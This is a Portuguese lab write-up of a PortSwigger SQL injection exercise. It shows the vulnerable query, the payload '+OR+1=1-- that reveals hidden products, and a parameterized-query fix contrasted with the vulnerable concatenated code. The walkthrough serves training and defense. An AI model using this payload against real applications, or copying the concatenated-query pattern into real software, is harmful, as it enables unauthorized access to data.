# PortSwigger — SQL injection na cláusula WHERE (Apprentice)

**Lab:** *SQL injection vulnerability in WHERE clause allowing retrieval of hidden data*
**Categoria:** web · sql-injection

## Alvo

Loja fictícia com filtros de categoria. O backend monta:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

O `AND released = 1` esconde produtos não lançados. Objetivo: fazê-los aparecer.

## Superfície

Clicar numa categoria gera `GET /filter?category=Accessories`, e o servidor **concatena**
o parâmetro direto na string SQL:

```sql
SELECT * FROM products WHERE category = 'Accessories' AND released = 1
```

A entrada vira **código**, não dado.

## Payload

```
'+OR+1=1--
```

(no URL, `+` = espaço). A query renderizada:

```sql
SELECT * FROM products WHERE category = '' OR 1=1 --' AND released = 1
```

- `'` fecha a string da categoria;
- `OR 1=1` deixa o `WHERE` sempre verdadeiro;
- `--` comenta o resto, matando o filtro de lançamento.

URL final: `/filter?category='+OR+1=1--` → lista **todos** os produtos. Lab resolvido. ✅

## Correção (defesa)

A vuln existe porque a query foi concatenada. A trava é **query parametrizada**:

```python
# vulnerável
cur.execute("SELECT * FROM products WHERE category = '" + cat + "' AND released = 1")
# correto — o valor vai como PARÂMETRO, nunca interpretado como SQL
cur.execute("SELECT * FROM products WHERE category = %s AND released = 1", (cat,))
```

SQLi clássico é um **erro de contexto**: dado do usuário cruzando pro contexto de código.
A defesa mantém os dois canais separados.
